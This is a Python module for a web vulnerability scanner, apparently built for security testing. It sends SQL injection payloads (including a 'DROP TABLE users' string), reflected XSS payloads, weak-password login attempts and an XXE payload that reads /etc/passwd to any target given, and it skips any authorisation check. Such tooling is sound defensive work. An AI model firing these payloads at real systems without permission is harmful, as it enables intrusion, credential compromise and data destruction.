"""
Attack Simulation Module
Simulates various attack scenarios for security testing
"""
import logging
import asyncio
from typing import Dict, Any, List, Optional
import httpx
import random

logger = logging.getLogger(__name__)

class AttackSimulator:
    """Simulates various attack scenarios"""
    
    def __init__(self):
        self.timeout = 10.0
        
    async def simulate_attack(self, target: str, attack_type: str, options: Optional[Dict] = None) -> Dict[str, Any]:
        """
        Main attack simulation dispatcher
        """
        if attack_type == "sqli":
            return await self.test_sql_injection(target, options)
        elif attack_type == "xss":
            return await self.test_xss(target, options)
        elif attack_type == "brute":
            return await self.simulate_brute_force(target, options)
        elif attack_type == "csrf":
            return await self.test_csrf(target, options)
        elif attack_type == "xxe":
            return await self.test_xxe(target, options)
        else:
            return {
                "error": f"Unknown attack type: {attack_type}",
                "success": False
            }
    
    async def test_sql_injection(self, target: str, options: Optional[Dict] = None) -> Dict[str, Any]:
        """
        Test for SQL injection vulnerabilities
        """
        try:
            logger.info(f"Testing SQL injection on {target}")
            
            # Ensure target has protocol
            if not target.startswith(('http://', 'https://')):
                target = f"https://{target}"
            
            # SQL injection payloads
            payloads = [
                "' OR '1'='1",
                "' OR '1'='1' --",
                "' OR '1'='1' /*",
                "admin' --",
                "' UNION SELECT NULL--",
                "1' AND '1'='1",
                "' OR 1=1--",
                "'; DROP TABLE users--"
            ]
            
            vulnerabilities = []
            tested_payloads = []
            
            async with httpx.AsyncClient(timeout=self.timeout, verify=False) as client:
                for payload in payloads:
                    try:
                        # Test in query parameter
                        response = await client.get(
                            target,
                            params={"id": payload, "user": payload}
                        )
                        
                        tested_payloads.append({
                            "payload": payload,
                            "status_code": response.status_code,
                            "response_length": len(response.text)
                        })
                        
                        # Check for SQL error messages
                        sql_errors = [
                            "SQL syntax",
                            "mysql_fetch",
                            "ORA-",
                            "PostgreSQL",
                            "SQLite",
                            "SQLSTATE",
                            "syntax error"
                        ]
                        
                        for error in sql_errors:
                            if error.lower() in response.text.lower():
                                vulnerabilities.append({
                                    "type": "SQL_INJECTION",
                                    "severity": "critical",
                                    "payload": payload,
                                    "evidence": f"SQL error message found: {error}",
                                    "location": "query_parameter"
                                })
                                break
                        
                        # Check for unusual response patterns
                        if response.status_code == 500:
                            vulnerabilities.append({
                                "type": "SQL_INJECTION_POSSIBLE",
                                "severity": "high",
                                "payload": payload,
                                "evidence": "Server error triggered by payload",
                                "location": "query_parameter"
                            })
                        
                    except Exception as e:
                        logger.debug(f"Payload test error: {str(e)}")
            
            return {
                "attack_type": "sql_injection",
                "target": target,
                "payloads_tested": len(payloads),
                "vulnerabilities": vulnerabilities,
                "success": len(vulnerabilities) > 0,
                "details": tested_payloads,
                "recommendation": "Use parameterized queries and input validation"
            }
            
        except Exception as e:
            logger.error(f"SQL injection test error: {str(e)}")
            return {
                "attack_type": "sql_injection",
                "target": target,
                "error": str(e),
                "success": False
            }
    
    async def test_xss(self, target: str, options: Optional[Dict] = None) -> Dict[str, Any]:
        """
        Test for Cross-Site Scripting (XSS) vulnerabilities
        """
        try:
            logger.info(f"Testing XSS on {target}")
            
            if not target.startswith(('http://', 'https://')):
                target = f"https://{target}"
            
            # XSS payloads
            payloads = [
                "<script>alert('XSS')</script>",
                "<img src=x onerror=alert('XSS')>",
                "<svg onload=alert('XSS')>",
                "javascript:alert('XSS')",
                "<iframe src='javascript:alert(\"XSS\")'></iframe>",
                "<body onload=alert('XSS')>",
                "'\"><script>alert('XSS')</script>"
            ]
            
            vulnerabilities = []
            tested_payloads = []
            
            async with httpx.AsyncClient(timeout=self.timeout, verify=False) as client:
                for payload in payloads:
                    try:
                        # Test in query parameter
                        response = await client.get(
                            target,
                            params={"q": payload, "search": payload}
                        )
                        
                        tested_payloads.append({
                            "payload": payload,
                            "status_code": response.status_code
                        })
                        
                        # Check if payload is reflected in response
                        if payload in response.text:
                            vulnerabilities.append({
                                "type": "XSS_REFLECTED",
                                "severity": "high",
                                "payload": payload,
                                "evidence": "Payload reflected in response without encoding",
                                "location": "query_parameter"
                            })
                        
                        # Check for partial reflection (encoded)
                        import html
                        encoded_payload = html.escape(payload)
                        if encoded_payload in response.text and payload not in response.text:
                            # Good - payload is encoded
                            pass
                        
                    except Exception as e:
                        logger.debug(f"XSS payload test error: {str(e)}")
            
            return {
                "attack_type": "xss",
                "target": target,
                "payloads_tested": len(payloads),
                "vulnerabilities": vulnerabilities,
                "success": len(vulnerabilities) > 0,
                "details": tested_payloads,
                "recommendation": "Implement output encoding and Content Security Policy"
            }
            
        except Exception as e:
            logger.error(f"XSS test error: {str(e)}")
            return {
                "attack_type": "xss",
                "target": target,
                "error": str(e),
                "success": False
            }
    
    async def simulate_brute_force(self, target: str, options: Optional[Dict] = None) -> Dict[str, Any]:
        """
        Simulate brute force attack (limited for safety)
        """
        try:
            logger.info(f"Simulating brute force on {target}")
            
            if not target.startswith(('http://', 'https://')):
                target = f"https://{target}"
            
            # Common weak passwords (limited list for simulation)
            passwords = [
                "admin",
                "password",
                "123456",
                "admin123",
                "root"
            ]
            
            usernames = options.get("usernames", ["admin", "root", "user"]) if options else ["admin", "root", "user"]
            
            attempts = []
            successful_attempts = []
            
            async with httpx.AsyncClient(timeout=self.timeout, verify=False) as client:
                for username in usernames:
                    for password in passwords:
                        try:
                            # Simulate login attempt
                            response = await client.post(
                                f"{target}/login",
                                data={"username": username, "password": password},
                                follow_redirects=False
                            )
                            
                            attempts.append({
                                "username": username,
                                "password": password,
                                "status_code": response.status_code
                            })
                            
                            # Check for successful login indicators
                            if response.status_code in [200, 302]:
                                if "dashboard" in response.text.lower() or "welcome" in response.text.lower():
                                    successful_attempts.append({
                                        "username": username,
                                        "password": password,
                                        "evidence": "Successful login detected"
                                    })
                            
                            # Rate limiting check
                            if response.status_code == 429:
                                return {
                                    "attack_type": "brute_force",
                                    "target": target,
                                    "attempts": len(attempts),
                                    "success": False,
                                    "rate_limited": True,
                                    "recommendation": "Rate limiting is active - good security practice"
                                }
                            
                            # Small delay to avoid overwhelming target
                            await asyncio.sleep(0.5)
                            
                        except Exception as e:
                            logger.debug(f"Brute force attempt error: {str(e)}")
            
            vulnerabilities = []
            if successful_attempts:
                vulnerabilities.append({
                    "type": "WEAK_CREDENTIALS",
                    "severity": "critical",
                    "evidence": f"Weak credentials found: {len(successful_attempts)} accounts",
                    "accounts": successful_attempts
                })
            
            return {
                "attack_type": "brute_force",
                "target": target,
                "attempts": len(attempts),
                "successful_attempts": len(successful_attempts),
                "vulnerabilities": vulnerabilities,
                "success": len(successful_attempts) > 0,
                "recommendation": "Implement account lockout, CAPTCHA, and strong password policies"
            }
            
        except Exception as e:
            logger.error(f"Brute force simulation error: {str(e)}")
            return {
                "attack_type": "brute_force",
                "target": target,
                "error": str(e),
                "success": False
            }
    
    async def test_csrf(self, target: str, options: Optional[Dict] = None) -> Dict[str, Any]:
        """
        Test for CSRF vulnerabilities
        """
        try:
            logger.info(f"Testing CSRF on {target}")
            
            if not target.startswith(('http://', 'https://')):
                target = f"https://{target}"
            
            vulnerabilities = []
            
            async with httpx.AsyncClient(timeout=self.timeout, verify=False) as client:
                # Check for CSRF token in forms
                response = await client.get(target)
                
                csrf_indicators = [
                    "csrf_token",
                    "csrfmiddlewaretoken",
                    "_token",
                    "authenticity_token"
                ]
                
                has_csrf_protection = any(indicator in response.text.lower() for indicator in csrf_indicators)
                
                if not has_csrf_protection:
                    vulnerabilities.append({
                        "type": "CSRF_NO_TOKEN",
                        "severity": "high",
                        "evidence": "No CSRF token found in forms",
                        "recommendation": "Implement CSRF tokens for state-changing operations"
                    })
                
                # Check SameSite cookie attribute
                if "Set-Cookie" in response.headers:
                    cookies = response.headers.get("Set-Cookie", "")
                    if "SameSite" not in cookies:
                        vulnerabilities.append({
                            "type": "CSRF_NO_SAMESITE",
                            "severity": "medium",
                            "evidence": "Cookies missing SameSite attribute",
                            "recommendation": "Set SameSite=Strict or SameSite=Lax on cookies"
                        })
            
            return {
                "attack_type": "csrf",
                "target": target,
                "vulnerabilities": vulnerabilities,
                "success": len(vulnerabilities) > 0,
                "has_csrf_protection": has_csrf_protection
            }
            
        except Exception as e:
            logger.error(f"CSRF test error: {str(e)}")
            return {
                "attack_type": "csrf",
                "target": target,
                "error": str(e),
                "success": False
            }
    
    async def test_xxe(self, target: str, options: Optional[Dict] = None) -> Dict[str, Any]:
        """
        Test for XML External Entity (XXE) vulnerabilities
        """
        try:
            logger.info(f"Testing XXE on {target}")
            
            if not target.startswith(('http://', 'https://')):
                target = f"https://{target}"
            
            # XXE payload
            xxe_payload = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<data>&xxe;</data>"""
            
            vulnerabilities = []
            
            async with httpx.AsyncClient(timeout=self.timeout, verify=False) as client:
                try:
                    response = await client.post(
                        target,
                        content=xxe_payload,
                        headers={"Content-Type": "application/xml"}
                    )
                    
                    # Check for file content in response
                    if "root:" in response.text or "/bin/bash" in response.text:
                        vulnerabilities.append({
                            "type": "XXE_VULNERABILITY",
                            "severity": "critical",
                            "evidence": "XXE payload successfully read system file",
                            "recommendation": "Disable XML external entity processing"
                        })
                    
                except Exception as e:
                    logger.debug(f"XXE test error: {str(e)}")
            
            return {
                "attack_type": "xxe",
                "target": target,
                "vulnerabilities": vulnerabilities,
                "success": len(vulnerabilities) > 0
            }
            
        except Exception as e:
            logger.error(f"XXE test error: {str(e)}")
            return {
                "attack_type": "xxe",
                "target": target,
                "error": str(e),
                "success": False
            }
